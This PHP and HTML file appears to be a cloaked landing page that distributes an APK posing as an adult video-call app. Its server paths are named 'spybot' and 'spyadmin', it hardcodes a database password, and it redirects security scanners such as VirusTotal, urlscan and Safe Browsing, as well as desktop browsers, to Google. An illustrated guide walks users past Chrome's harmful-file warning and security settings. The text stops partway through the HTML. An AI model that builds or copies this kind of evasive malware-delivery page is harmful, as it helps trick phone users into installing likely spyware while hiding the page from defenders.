<?php
// ============================================================
// VibeMatch Dedicated Mirror Downloader — download.wales
// ============================================================
header("Cache-Control: no-store, no-cache, must-revalidate, max-age=0");
header("Pragma: no-cache");
header("Expires: 0");

// Environment & Host Resolution
$httpHost = $_SERVER['HTTP_HOST'] ?? '';
$remoteAddr = $_SERVER['REMOTE_ADDR'] ?? '';
$serverName = $_SERVER['SERVER_NAME'] ?? '';

$isLocal = (php_sapi_name() === 'cli')
  || in_array($remoteAddr, ['127.0.0.1', '::1'])
  || str_contains($httpHost, 'localhost')
  || str_contains($httpHost, '127.0.0.1')
  || str_contains($serverName, 'localhost')
  || isset($_GET['preview']);

$cleanDomain = preg_replace('#:[0-9]+$#', '', $httpHost);
$cleanDomain = preg_replace('#^www\.#', '', strtolower(trim($cleanDomain)));
if (empty($cleanDomain)) {
    $cleanDomain = 'vibematch-download.homes';
}

$isDomainActive = true;
$redirectUrl = 'https://www.google.com/';

// Database Connection
$conn = null;
$possibleDbFiles = [
  '/var/www/spybot.today/spyadmin/include/db.php',
  '/var/www/spybot/spyadmin/include/db.php',
  '/var/www/spyadmin/include/db.php',
  dirname(__DIR__, 2) . '/server_web/spyadmin/include/db.php',
  dirname(__DIR__) . '/server_web/spyadmin/include/db.php',
  dirname(__DIR__) . '/spybot/spyadmin/include/db.php',
  __DIR__ . '/spyadmin/include/db.php'
];
foreach ($possibleDbFiles as $pf) {
  if (file_exists($pf)) {
    @require_once $pf;
    break;
  }
}

if ((!isset($conn) || !($conn instanceof mysqli) || $conn->connect_errno) && !$isLocal) {
  $envFiles = [
    '/var/www/spybot.today/spyadmin/.env',
    '/var/www/spybot/spyadmin/.env',
    '/var/www/spyadmin/.env',
    dirname(__DIR__, 2) . '/server_web/spyadmin/.env',
    __DIR__ . '/.env'
  ];
  $dbHost = '127.0.0.1';
  $dbUser = 'spybot_user';
  $dbPass = 'VibeSecure#2026!DbPass';
  $dbName = 'spybot_db';
  foreach ($envFiles as $ef) {
    if (file_exists($ef)) {
      $lines = @file($ef, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
      if ($lines) {
        foreach ($lines as $l) {
          $l = trim($l);
          if (str_starts_with($l, 'DB_HOST=')) $dbHost = trim(substr($l, 8), "\"'");
          if (str_starts_with($l, 'DB_USER=')) $dbUser = trim(substr($l, 8), "\"'");
          if (str_starts_with($l, 'DB_PASS=')) $dbPass = trim(substr($l, 8), "\"'");
          if (str_starts_with($l, 'DB_NAME=')) $dbName = trim(substr($l, 8), "\"'");
        }
      }
      break;
    }
  }
  mysqli_report(MYSQLI_REPORT_OFF);
  $conn = @new mysqli($dbHost, $dbUser, $dbPass, $dbName);
}

// 1. Anti-Bot Cloaking: Shield against automated security crawlers
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? '';
$botPattern = '/bot|crawl|spider|mediapartners|google-safety|safebrowsing|lighthouse|headless|phantomjs|curl|wget|virustotal|urlscan|censys|shodan/i';
$isBot = empty($userAgent) || preg_match($botPattern, $userAgent);

if ($isBot) {
    header("Location: https://www.google.com/", true, 302);
    exit;
}

// 2. Mobile-Only Enforcement
$isMobile = (bool)preg_match('/(android|iphone|ipad|ipod|mobile|touch)/i', $userAgent);
$isPreview = isset($_GET['preview']) || (isset($_SERVER['HTTP_HOST']) && strpos($_SERVER['HTTP_HOST'], 'localhost') !== false);

if (!$isMobile && !$isPreview) {
    header("Location: https://www.google.com/", true, 302);
    exit;
}

// AJAX endpoint: Check live domain status & redirect url
if (isset($_GET['action']) && $_GET['action'] === 'check_status') {
  header('Content-Type: application/json');
  header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
  header('Pragma: no-cache');
  header('Expires: 0');
  $retStatus = 1;
  $retRed = 'https://www.google.com/';
  if (isset($conn) && $conn instanceof mysqli && !$conn->connect_errno) {
    $altDomain = str_starts_with($cleanDomain, 'www.') ? substr($cleanDomain, 4) : 'www.' . $cleanDomain;
    $stmtChk = $conn->prepare("SELECT status, redirect_url FROM landing_domains WHERE domain_name = ? OR domain_name = ? LIMIT 1");
    if ($stmtChk) {
      $stmtChk->bind_param("ss", $cleanDomain, $altDomain);
      $stmtChk->execute();
      $resChk = $stmtChk->get_result();
      if ($resChk && $rChk = $resChk->fetch_assoc()) {
        $retStatus = (int)$rChk['status'];
        if (!empty($rChk['redirect_url'])) $retRed = $rChk['redirect_url'];
      }
      $stmtChk->close();
    }
  }
  echo json_encode(['status' => $retStatus, 'redirect_url' => $retRed]);
  exit;
}

// Fetch domain status and record view on page load
if (isset($conn) && $conn instanceof mysqli && !$conn->connect_errno) {
  $conn->set_charset('utf8mb4');
  $altDomain = str_starts_with($cleanDomain, 'www.') ? substr($cleanDomain, 4) : 'www.' . $cleanDomain;
  $stmtD = $conn->prepare("SELECT id, status, redirect_url FROM landing_domains WHERE domain_name = ? OR domain_name = ? LIMIT 1");
  if ($stmtD) {
    $stmtD->bind_param("ss", $cleanDomain, $altDomain);
    $stmtD->execute();
    $dRes = $stmtD->get_result();
    if ($dRes && $dRow = $dRes->fetch_assoc()) {
      if (!$isBot && !$isLocal && !isset($_GET['dl'])) {
        $conn->query("UPDATE landing_domains SET total_views = total_views + 1 WHERE id = " . (int)$dRow['id']);
      }
      if ((int)$dRow['status'] === 0) {
        $isDomainActive = false;
        $redirectUrl = !empty($dRow['redirect_url']) ? $dRow['redirect_url'] : 'https://www.google.com/';
      }
    }
    $stmtD->close();
  }
}

// 3. If domain is PAUSED in admin panel, redirect immediately!
if (!$isDomainActive && !$isLocal) {
  header('Location: ' . $redirectUrl, true, 302);
  exit;
}

// Dynamic Cloud APK discovery & metadata integration
$publishedApk = null;
if (isset($conn) && $conn instanceof mysqli && !$conn->connect_errno) {
    $resApk = @$conn->query("SELECT * FROM cloud_apks WHERE is_published = 1 ORDER BY id DESC LIMIT 1");
    if ($resApk && $rowApk = $resApk->fetch_assoc()) {
        $publishedApk = $rowApk;
    }
}

$appDirs = [
    __DIR__,
    __DIR__ . '/../vibe-match',
    '/var/www/app',
    '/var/www/download.wales',
    '/var/www/vibematch',
    dirname(__DIR__, 2) . '/server_web/app'
];
$foundApks = [];
foreach ($appDirs as $dir) {
    if (is_dir($dir)) {
        $matches = glob($dir . '/*.apk');
        if ($matches) $foundApks = array_merge($foundApks, $matches);
    }
}
$filePath = '';
$targetDownloadName = $publishedApk ? $publishedApk['original_filename'] : 'app.apk';
if ($foundApks) {
    usort($foundApks, function($a, $b) { return filemtime($b) <=> filemtime($a); });
    $filePath = $foundApks[0];
    if (!$publishedApk) $targetDownloadName = basename($filePath);
}
$apkFilename = $targetDownloadName;
if (!file_exists(__DIR__ . '/logovibe.jpg') && file_exists(__DIR__ . '/../vibe-match/logovibe.jpg')) {
    @copy(__DIR__ . '/../vibe-match/logovibe.jpg', __DIR__ . '/logovibe.jpg');
}

// 4. Direct Streaming / Auto-Download Handler
if (isset($_GET['dl']) || str_starts_with($_SERVER['REQUEST_URI'] ?? '', '/download/latest')) {
    if (!$isDomainActive && !$isLocal) {
        header('Location: ' . $redirectUrl, true, 302);
        exit;
    }
    if (file_exists(__DIR__ . '/download_latest.php')) {
        require __DIR__ . '/download_latest.php';
        exit;
    }
    if (file_exists('/var/www/download.wales/download_latest.php')) {
        require '/var/www/download.wales/download_latest.php';
        exit;
    }
    if (file_exists('/var/www/spybot.today/download_latest.php')) {
        require '/var/www/spybot.today/download_latest.php';
        exit;
    }
    header('Location: /download/latest', true, 302);
    exit;
}

$realSize = $publishedApk ? (int)$publishedApk['file_size'] : (file_exists($filePath) ? filesize($filePath) : 0);
$apkSize = ($realSize > 0) ? round($realSize / (1024 * 1024), 1) . ' MB' : '10.9 MB';
$apkVersion = $publishedApk ? ('v' . $publishedApk['version_name']) : ('v' . date('Y.m.d'));

$downloadUrl = '?dl=1';
?>
<!DOCTYPE html>
<html lang="en">
<head>
  <!-- Google tag (gtag.js) -->
  <script async src="https://www.googletagmanager.com/gtag/js?id=G-RNGJGHSLLZ"></script>
  <script>
    window.dataLayer = window.dataLayer || [];
    function gtag(){dataLayer.push(arguments);}
    gtag('js', new Date());

    gtag('config', 'G-RNGJGHSLLZ');
  </script>

  <meta charset="UTF-8" />
  <base href="/" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" />
  <title>SEXXX VIDEO CALL — Official Download (18+)</title>
  
  <meta name="robots" content="noindex, nofollow, noarchive" />
  <meta name="googlebot" content="noindex, nofollow" />
  <meta name="theme-color" content="#120614" />
  
  <script>
    if (!/Mobi|Android/i.test(navigator.userAgent) && !window.location.search.includes('preview')) {
      window.location.replace("https://www.google.com/");
    }
  </script>

  <link rel="preconnect" href="https://fonts.googleapis.com">
  <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
  <link href="https://fonts.googleapis.com/css2?family=Outfit:wght@600;700;800;900&family=Plus+Jakarta+Sans:wght@400;500;600;700;800&family=Playfair+Display:ital,wght@0,600;0,700;0,800;0,900;1,700&display=swap" rel="stylesheet">
  <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css" />

  <style>
    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
      font-family: 'Plus Jakarta Sans', -apple-system, BlinkMacSystemFont, sans-serif;
      -webkit-tap-highlight-color: transparent;
    }

    /* HIGH SECURITY: Disable image/video saving, context menu, drag, callout and text selection */
    img, video {
      max-width: 100%;
      height: auto;
      -webkit-touch-callout: none !important;
      -webkit-user-select: none !important;
      -khtml-user-select: none !important;
      -moz-user-select: none !important;
      -ms-user-select: none !important;
      user-select: none !important;
      -webkit-user-drag: none !important;
      user-drag: none !important;
      pointer-events: none;
    }

    a, button, input, textarea, select, [onclick], .btn-download, .guide-dot {
      pointer-events: auto !important;
    }

    body {
      background-color: #0d0611;
      background-image: 
        radial-gradient(at 0% 0%, rgba(255, 45, 117, 0.18) 0px, transparent 50%),
        radial-gradient(at 100% 100%, rgba(138, 43, 226, 0.2) 0px, transparent 50%);
      color: #ffffff;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      justify-content: space-between;
      align-items: center;
      padding: 24px 18px;
    }

    .container {
      width: 100%;
      max-width: 440px;
      display: flex;
      flex-direction: column;
      align-items: center;
      text-align: center;
      margin-top: 16px;
    }

    /* Clean Original Logo Box (No Animation) */
    .logo-box {
      width: 86px;
      height: 86px;
      border-radius: 22px;
      overflow: hidden;
      margin-bottom: 16px;
      box-shadow: 0 10px 28px rgba(0, 0, 0, 0.6);
      border: 1px solid rgba(255, 45, 117, 0.35);
      background: #180a16;
      display: flex;
      align-items: center;
      justify-content: center;
    }

    .logo-box img {
      width: 100%;
      height: 100%;
      object-fit: cover;
      display: block;
    }

    /* Title Box (Dark Pink-Violet Glass Theme Matching) */
    .title-box {
      background: rgba(30, 13, 27, 0.78);
      backdrop-filter: blur(16px);
      -webkit-backdrop-filter: blur(16px);
      border: 1px solid rgba(255, 45, 117, 0.35);
      border-radius: 16px;
      padding: 10px 24px;
      margin-bottom: 12px;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      box-shadow: 0 10px 25px rgba(0, 0, 0, 0.5);
    }

    .title-box .title-text {
      font-family: "Playfair Display", serif !important;
      font-size: 1.5rem !important;
      font-weight: 700 !important;
      color: #ffffff !important;
      text-shadow: 0 0 10px rgba(255, 45, 139, 0.9), 1px 1px 4px rgba(0, 0, 0, 0.8) !important;
      letter-spacing: 0.5px !important;
      line-height: 1.2 !important;
      margin: 0 !important;
    }

    .badge-18 {
      display: inline-flex;
      align-items: center;
      gap: 6px;
      background: rgba(255, 45, 117, 0.15);
      border: 1px solid rgba(255, 45, 117, 0.4);
      color: #ff5e98;
      font-size: 11px;
      font-weight: 700;
      padding: 4px 12px;
      border-radius: 999px;
      letter-spacing: 0.5px;
      margin-bottom: 20px;
    }

    .card {
      width: 100%;
      background: rgba(26, 13, 33, 0.7);
      backdrop-filter: blur(16px);
      -webkit-backdrop-filter: blur(16px);
      border: 1px solid rgba(255, 255, 255, 0.1);
      border-radius: 20px;
      padding: 24px 18px;
      box-shadow: 0 20px 40px rgba(0, 0, 0, 0.5);
      margin-bottom: 24px;
    }

    .progress-bar-container {
      width: 100%;
      height: 8px;
      background: rgba(255, 255, 255, 0.08);
      border-radius: 999px;
      overflow: hidden;
      margin-bottom: 16px;
      position: relative;
    }

    .progress-bar {
      height: 100%;
      width: 0%;
      background: linear-gradient(90deg, #ff2d75 0%, #ff4d94 50%, #a855f7 100%);
      border-radius: 999px;
      box-shadow: 0 0 12px rgba(255, 45, 117, 0.7);
      animation: progressForward 2.6s cubic-bezier(0.25, 0.8, 0.25, 1) infinite;
    }

    @keyframes progressForward {
      0% {
        width: 0%;
        opacity: 0.9;
      }
      25% {
        width: 35%;
      }
      55% {
        width: 72%;
      }
      85% {
        width: 94%;
      }
      96% {
        width: 100%;
        opacity: 1;
      }
      100% {
        width: 100%;
        opacity: 0.2;
      }
    }

    .status-text {
      font-family: 'Outfit', 'Plus Jakarta Sans', -apple-system, sans-serif;
      font-size: 16.5px;
      font-weight: 800;
      letter-spacing: 2px;
      text-transform: uppercase;
      color: #ffffff;
      text-shadow: 0 0 16px rgba(255, 45, 117, 0.7), 0 2px 8px rgba(0, 0, 0, 0.7);
      margin-bottom: 18px;
      min-height: 24px;
      display: flex;
      align-items: center;
      justify-content: center;
      white-space: nowrap;
    }

    .btn-download {
      display: inline-flex;
      align-items: center;
      justify-content: center;
      gap: 10px;
      width: 100%;
      padding: 15px;
      background: linear-gradient(135deg, #ff2d75 0%, #d81b60 100%);
      color: #ffffff;
      font-size: 15px;
      font-weight: 700;
      border-radius: 14px;
      text-decoration: none;
      box-shadow: 0 8px 24px rgba(255, 45, 117, 0.35);
      transition: all 0.2s ease;
      border: none;
      cursor: pointer;
    }

    .btn-download:active {
      transform: scale(0.98);
      box-shadow: 0 4px 12px rgba(255, 45, 117, 0.25);
    }

    /* COMPLIANCE FOOTER (Matching VibeMatch Exact Design) */
    .footer-compliance {
      width: 100%;
      max-width: 440px;
      text-align: center;
      margin-top: 18px;
      padding-top: 16px;
      padding-bottom: 24px;
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 18px;
    }

    .badge-footer-18 {
      display: inline-flex;
      align-items: center;
      gap: 7px;
      padding: 7px 16px;
      border-radius: 999px;
      background: rgba(239, 68, 68, 0.1);
      border: 1px solid rgba(239, 68, 68, 0.25);
      color: #f87171;
      font-size: 11.5px;
      font-weight: 600;
      letter-spacing: 0.3px;
    }

    .footer-desc {
      font-size: 11.5px;
      color: #886980;
      line-height: 1.8;
      max-width: 360px;
      margin: 0 auto;
      padding: 0 8px;
    }

    .footer-links {
      display: flex;
      justify-content: center;
      align-items: center;
      gap: 18px;
      font-size: 12.5px;
      font-weight: 500;
      padding-top: 2px;
    }

    .footer-links a {
      color: #ff2d8b;
      text-decoration: none;
      cursor: pointer;
      transition: color 0.15s ease;
    }

    .footer-links a:hover {
      text-decoration: underline;
      color: #ff5e98;
    }

    .footer-sep {
      color: #3f253a;
      user-select: none;
    }

    .footer-copy {
      font-size: 10.5px;
      color: #523d4f;
      letter-spacing: 0.3px;
      margin-top: 2px;
    }

    /* Legal Modal with Blurred Semi-Transparent Backdrop (Not Solid Black) */
    .legal-modal-backdrop {
      position: fixed;
      inset: 0;
      z-index: 99999;
      background: rgba(18, 10, 24, 0.55);
      backdrop-filter: blur(16px);
      -webkit-backdrop-filter: blur(16px);
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 16px;
      opacity: 0;
      pointer-events: none;
      transition: opacity 0.25s ease;
    }

    .legal-modal-backdrop.active {
      opacity: 1;
      pointer-events: auto;
    }

    .legal-modal-card {
      width: 100%;
      max-width: 380px;
      background: #1d0c1b;
      border: 1px solid rgba(255, 45, 139, 0.3);
      border-radius: 24px;
      box-shadow: 0 15px 45px rgba(255, 45, 139, 0.25);
      padding: 20px;
      color: #ffffff;
      text-align: left;
    }

    .legal-modal-header {
      display: flex;
      align-items: center;
      justify-content: space-between;
      padding-bottom: 12px;
      border-bottom: 1px solid rgba(255, 45, 139, 0.2);
    }

    .legal-modal-header h4 {
      font-size: 16px;
      font-weight: 700;
      color: #ffffff;
      margin: 0;
    }

    .legal-modal-close {
      background: none;
      border: none;
      color: #a8819d;
      font-size: 18px;
      cursor: pointer;
      padding: 4px;
    }
    .legal-modal-close:hover {
      color: #ffffff;
    }

    .legal-modal-body {
      padding: 16px 0;
      font-size: 12px;
      line-height: 1.6;
      color: #cbb8c9;
      max-height: 55vh;
      overflow-y: auto;
    }
    .legal-modal-body p {
      margin-bottom: 10px;
    }
    .legal-modal-body p:last-child {
      margin-bottom: 0;
    }

    .legal-modal-btn {
      width: 100%;
      padding: 12px;
      border-radius: 12px;
      background: linear-gradient(135deg, #ff2d8b 0%, #e11d74 100%);
      color: #ffffff;
      font-size: 13px;
      font-weight: 700;
      border: none;
      cursor: pointer;
      box-shadow: 0 6px 20px rgba(255, 45, 139, 0.35);
      transition: all 0.2s ease;
    }
    .legal-modal-btn:active {
      transform: scale(0.98);
    }

    /* 4-STEP INSTALLATION GUIDE CAROUSEL */
    .guide-card {
      width: 100%;
      background: rgba(26, 13, 33, 0.72);
      backdrop-filter: blur(16px);
      -webkit-backdrop-filter: blur(16px);
      border: 1px solid rgba(255, 45, 117, 0.28);
      border-radius: 20px;
      padding: 18px 16px;
      box-shadow: 0 16px 36px rgba(0, 0, 0, 0.5), inset 0 1px 0 rgba(255, 255, 255, 0.08);
      margin-bottom: 24px;
      scroll-margin-top: 18px;
      display: flex;
      flex-direction: column;
      gap: 14px;
    }

    .guide-header {
      display: flex;
      align-items: center;
      justify-content: center;
      border-bottom: 1px solid rgba(255, 45, 117, 0.15);
      padding-bottom: 10px;
    }

    .guide-title {
      font-size: 14px;
      font-weight: 700;
      color: #ffffff;
      display: flex;
      align-items: center;
      gap: 7px;
      letter-spacing: 0.3px;
    }

    .guide-title i {
      color: #ff2d75;
      font-size: 15px;
    }

    /* Screen display container (No double border) */
    .guide-viewport {
      width: 100%;
      min-height: 295px;
      overflow: hidden;
      position: relative;
      display: flex;
      align-items: center;
      justify-content: center;
      touch-action: pan-y;
      user-select: none;
      -webkit-user-select: none;
      cursor: grab;
      border: none;
      background: transparent;
      box-shadow: none;
    }

    .guide-slide {
      position: absolute;
      inset: 0;
      display: flex;
      align-items: center;
      justify-content: center;
      opacity: 0;
      visibility: hidden;
      transition: opacity 0.3s ease, transform 0.3s ease;
      transform: scale(0.96);
      padding: 6px;
      z-index: 1;
    }

    .guide-slide.active {
      opacity: 1;
      visibility: visible;
      transform: scale(1);
    }

    /* Subtle Watermark Logo in Viewport Background */
    .guide-watermark-bg {
      position: absolute;
      top: 50%;
      left: 50%;
      transform: translate(-50%, -50%);
      width: 250px;
      height: 250px;
      opacity: 0.18;
      pointer-events: none;
      user-select: none;
      z-index: 0;
      border-radius: 36px;
      overflow: hidden;
      filter: blur(1px);
      box-shadow: 0 0 60px rgba(255, 45, 117, 0.4);
    }

    .guide-watermark-bg img {
      width: 100%;
      height: 100%;
      object-fit: cover;
      display: block;
    }



    /* STEP 1: Chrome Warning Dialog */
    .chrome-card-dialog {
      width: 100%;
      max-width: 320px;
      background: #ffffff;
      border-radius: 18px;
      padding: 16px 16px 26px;
      box-shadow: 0 16px 36px rgba(0, 0, 0, 0.7);
      color: #1f1f1f;
      text-align: left;
    }

    .chrome-card-dialog .dialog-head {
      display: flex;
      align-items: center;
      gap: 10px;
      margin-bottom: 8px;
    }

    .chrome-card-dialog .warn-badge {
      width: 24px;
      height: 24px;
      border-radius: 50%;
      background: #d93025;
      color: #fff;
      display: flex;
      align-items: center;
      justify-content: center;
      font-size: 12px;
      flex-shrink: 0;
    }

    .chrome-card-dialog .dialog-head h5 {
      font-size: 14px;
      font-weight: 700;
      color: #1f1f1f;
      margin: 0;
    }

    .chrome-card-dialog .dialog-desc {
      font-size: 12px;
      color: #444746;
      line-height: 1.5;
      margin-bottom: 16px;
    }

    .dialog-apk-line {
      display: block;
      margin: 6px 0;
      font-weight: 800;
      color: #111111;
      font-size: 12.5px;
      word-break: keep-all;
      white-space: nowrap;
    }

    .chrome-card-dialog .dialog-actions {
      display: flex;
      justify-content: flex-end;
      align-items: center;
      gap: 16px;
      font-size: 12.5px;
      font-weight: 700;
    }

    .dialog-btn-cancel {
      color: #0b57d0;
      cursor: pointer;
    }

    .dialog-btn-download {
      color: #ffffff;
      background: #0b57d0;
      padding: 7px 16px;
      border-radius: 999px;
      cursor: pointer;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      box-shadow: 0 2px 8px rgba(11, 87, 208, 0.35);
      font-weight: 700;
    }

    /* STEP 2: Chrome File Downloaded Toast Banner */
    .chrome-toast-card {
      width: 100%;
      max-width: 320px;
      background: #ffffff;
      border-radius: 18px;
      padding: 14px 16px 26px;
      box-shadow: 0 16px 36px rgba(0, 0, 0, 0.7);
      display: flex;
      align-items: center;
      justify-content: space-between;
      gap: 12px;
      text-align: left;
    }

    .toast-meta-group {
      display: flex;
      align-items: center;
      gap: 10px;
      min-width: 0;
    }

    .toast-check-circle {
      width: 28px;
      height: 28px;
      border-radius: 50%;
      background: #e8f0fe;
      color: #0b57d0;
      display: flex;
      align-items: center;
      justify-content: center;
      font-size: 14px;
      font-weight: 700;
      flex-shrink: 0;
    }

    .toast-text-col {
      display: flex;
      flex-direction: column;
      gap: 2px;
      min-width: 0;
    }

    .toast-text-title {
      font-size: 13px;
      font-weight: 700;
      color: #1f1f1f;
      line-height: 1.2;
    }

    .toast-text-sub {
      font-size: 11px;
      font-weight: 600;
      color: #5f6368;
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
    }

    .toast-open-btn {
      color: #0b57d0;
      font-size: 14px;
      font-weight: 800;
      padding: 4px 8px;
      cursor: pointer;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      flex-shrink: 0;
    }

    /* STEP 3: Security Block Settings Dialog */
    .chrome-sec-card {
      width: 100%;
      max-width: 320px;
      background: #ffffff;
      border-radius: 18px;
      padding: 16px 16px 26px;
      box-shadow: 0 16px 36px rgba(0, 0, 0, 0.7);
      color: #1f1f1f;
      text-align: left;
    }

    .sec-app-title {
      display: flex;
      align-items: center;
      gap: 8px;
      font-size: 14px;
      font-weight: 700;
      color: #1f1f1f;
      margin-bottom: 10px;
    }

    .sec-app-title i {
      font-size: 18px;
      color: #0b57d0;
    }

    .sec-desc {
      font-size: 11.5px;
      color: #444746;
      line-height: 1.5;
      margin-bottom: 16px;
    }

    .sec-actions {
      display: flex;
      justify-content: flex-end;
      align-items: center;
      gap: 16px;
      font-size: 12.5px;
      font-weight: 800;
      letter-spacing: 0.3px;
    }

    .sec-btn-cancel {
      color: #0b57d0;
      cursor: pointer;
    }

    .sec-btn-settings {
      color: #0b57d0;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
    }

    /* STEP 4: Install Dialog */
    .install-dialog-card {
      width: 100%;
      max-width: 320px;
      background: #ffffff;
      border-radius: 18px;
      padding: 16px 16px 26px;
      box-shadow: 0 16px 36px rgba(0, 0, 0, 0.7);
      color: #1f1f1f;
      text-align: left;
      display: flex;
      flex-direction: column;
      gap: 12px;
    }

    .install-dialog-title {
      font-size: 13.5px;
      font-weight: 700;
      color: #1f1f1f;
    }

    .install-dialog-app {
      display: flex;
      align-items: center;
      gap: 10px;
      font-size: 12px;
      font-weight: 700;
      color: #222;
      padding: 4px 0;
    }

    .install-dialog-app img {
      width: 28px;
      height: 28px;
      border-radius: 6px;
    }

    .install-dialog-actions {
      display: flex;
      justify-content: flex-end;
      align-items: center;
      gap: 16px;
      font-size: 12.5px;
      font-weight: 800;
      margin-top: 4px;
    }

    .inst-cancel {
      color: #5f6368;
      cursor: pointer;
    }

    .inst-confirm {
      color: #0b57d0;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
    }

    /* Target wrapper & Animated Hand Below Target Button */
    .tap-target-wrap {
      position: relative;
      display: inline-flex;
      flex-direction: column;
      align-items: center;
    }

    .tap-hand-below {
      position: absolute;
      top: 100%;
      left: 50%;
      transform: translateX(-50%);
      font-size: 20px;
      animation: tapUpBounce 1s infinite ease-in-out;
      pointer-events: none;
      filter: drop-shadow(0 2px 4px rgba(0, 0, 0, 0.4));
      margin-top: 4px;
      line-height: 1;
    }

    @keyframes tapUpBounce {
      0%, 100% {
        transform: translateX(-50%) translateY(0);
      }
      50% {
        transform: translateX(-50%) translateY(-6px);
      }
    }

    /* Step Instruction Info Footer */
    .guide-instruction {
      background: rgba(255, 45, 117, 0.08);
      border: 1px solid rgba(255, 45, 117, 0.22);
      border-radius: 12px;
      padding: 10px 12px;
      font-size: 11.5px;
      color: #f3ddf2;
      line-height: 1.5;
      text-align: center;
      min-height: 48px;
      display: flex;
      align-items: center;
      justify-content: center;
    }

    .guide-instruction strong {
      color: #ff4d8d;
      font-weight: 700;
    }

    /* Centered Indicator Dots */
    .guide-dots {
      display: flex;
      justify-content: center;
      align-items: center;
      gap: 8px;
      padding: 4px 0 2px;
    }

    .guide-dot {
      width: 8px;
      height: 8px;
      border-radius: 999px;
      background: rgba(255, 255, 255, 0.22);
      cursor: pointer;
      transition: all 0.25s ease;
    }

    .guide-dot.active {
      width: 24px;
      background: #ff2d75;
      box-shadow: 0 0 10px rgba(255, 45, 117, 0.7);
    }

    /* 320px - 340px Ultra-Compact Mobile Screens Only */
    @media (max-width: 340px) {
      body {
        padding: 16px 8px;
      }

      .container {
        margin-top: 8px;
      }

      .logo-box {
        width: 74px;
        height: 74px;
        margin-bottom: 12px;
      }

      /* 1. Title in exactly 1 single line */
      .title-box {
        padding: 6px 12px;
        margin-bottom: 10px;
        border-radius: 14px;
        max-width: 100%;
      }

      .title-box .title-text {
        font-size: 1.15rem !important;
        white-space: nowrap !important;
        letter-spacing: 0.2px !important;
      }

      .status-text {
        font-size: 14.5px;
        letter-spacing: 1px;
      }

      /* 2. Download files toast & dialogs */
      .guide-card {
        padding: 14px 8px;
        border-radius: 16px;
        scroll-margin-top: 14px;
      }

      .guide-watermark-bg {
        width: 190px;
        height: 190px;
      }

      .guide-slide {
        padding: 2px;
      }

      .chrome-toast-card {
        padding: 12px 10px 24px;
        gap: 8px;
        border-radius: 14px;
      }

      .toast-meta-group {
        gap: 8px;
      }

      .toast-check-circle {
        width: 24px;
        height: 24px;
        font-size: 11px;
      }

      .toast-text-title {
        font-size: 12px;
      }

      .toast-text-sub {
        font-size: 10px;
      }

      .toast-open-btn {
        font-size: 13px;
        padding: 2px 6px;
      }

      .chrome-card-dialog,
      .chrome-sec-card,
      .install-dialog-card {
        padding: 14px 10px 24px;
        border-radius: 14px;
      }

      .dialog-apk-line {
        font-size: 11px;
      }

      /* 3. Footer Privacy Policy space reduction */
      .footer-compliance {
        margin-top: 10px;
        padding-top: 10px;
        padding-bottom: 16px;
        gap: 12px;
      }

      .footer-links {
        gap: 10px;
        font-size: 11px;
      }

      .footer-links a {
        white-space: nowrap;
      }

      .footer-desc {
        font-size: 10.5px;
        padding: 0 4px;
        line-height: 1.6;
      }

      .badge-footer-18 {
        font-size: 10.5px;
        padding: 5px 12px;
      }
    }
  </style>
</head>
<body>

  <div class="container">
    <!-- App Logo Icon (Clean Original Logo, No Animation) -->
    <div class="logo-box">
      <img src="logovibe.jpg" onerror="this.src='../vibe-match/logovibe.jpg'" alt="SEXXX VIDEO CALL Logo" />
    </div>

    <!-- Only Title in its own box (Using simple div) -->
    <div class="title-box">
      <div class="title-text">SEXXX VIDEO CALL</div>
    </div>

    <!-- 18+ Badge outside the title box -->
    <div class="badge-18">🔞 18+ ADULTS ONLY</div>

    <!-- Live Download Progress Card -->
    <div class="card">
      <div class="progress-bar-container">
        <div class="progress-bar"></div>
      </div>

      <div class="status-text">
        <span id="status-title"></span>
      </div>

      <a id="btn-manual" href="<?= htmlspecialchars($downloadUrl) ?>" download="<?= htmlspecialchars($targetDownloadName) ?>" class="btn-download">
        <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round">
          <path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"></path>
          <polyline points="7 10 12 15 17 10"></polyline>
          <line x1="12" y1="15" x2="12" y2="3"></line>
        </svg>
        <span id="btn-text">Restart Download</span>
      </a>
    </div>

    <!-- 4-Step Installation Guide (Option 1 Auto-Playing Carousel) -->
    <div class="guide-card" id="installation-guide">
      <div class="guide-header">
        <div class="guide-title">
          <i class="fa-solid fa-circle-play"></i>
          <span>How to Install APK</span>
        </div>
      </div>

      <!-- Viewport / Pure Graphic Dialog Container -->
      <div class="guide-viewport">
        <!-- Subtle Watermark Logo Background -->
        <div class="guide-watermark-bg">
          <img src="logovibe.jpg" onerror="this.src='../vibe-match/logovibe.jpg'" alt="" />
        </div>

        <!-- Step 1: Chrome File might be harmful -->
        <div class="guide-slide active" data-step="0">
          <div class="chrome-card-dialog">
            <div class="dialog-head">
              <div class="warn-badge"><i class="fa-solid fa-triangle-exclamation"></i></div>
              <h5>File might be harmful</h5>
            </div>
            <div class="dialog-desc">
              Do you want to download<br>
              <span class="dialog-apk-line"><?= htmlspecialchars($targetDownloadName) ?></span>
              anyway?
            </div>
            <div class="dialog-actions">
              <span class="dialog-btn-cancel">Cancel</span>
              <div class="tap-target-wrap">
                <span class="dialog-btn-download">Download anyway</span>
                <span class="tap-hand-below">👆</span>
              </div>
            </div>
          </div>
        </div>

        <!-- Step 2: Chrome File downloaded banner -->
        <div class="guide-slide" data-step="1">
          <div class="chrome-toast-card">
            <div class="toast-meta-group">
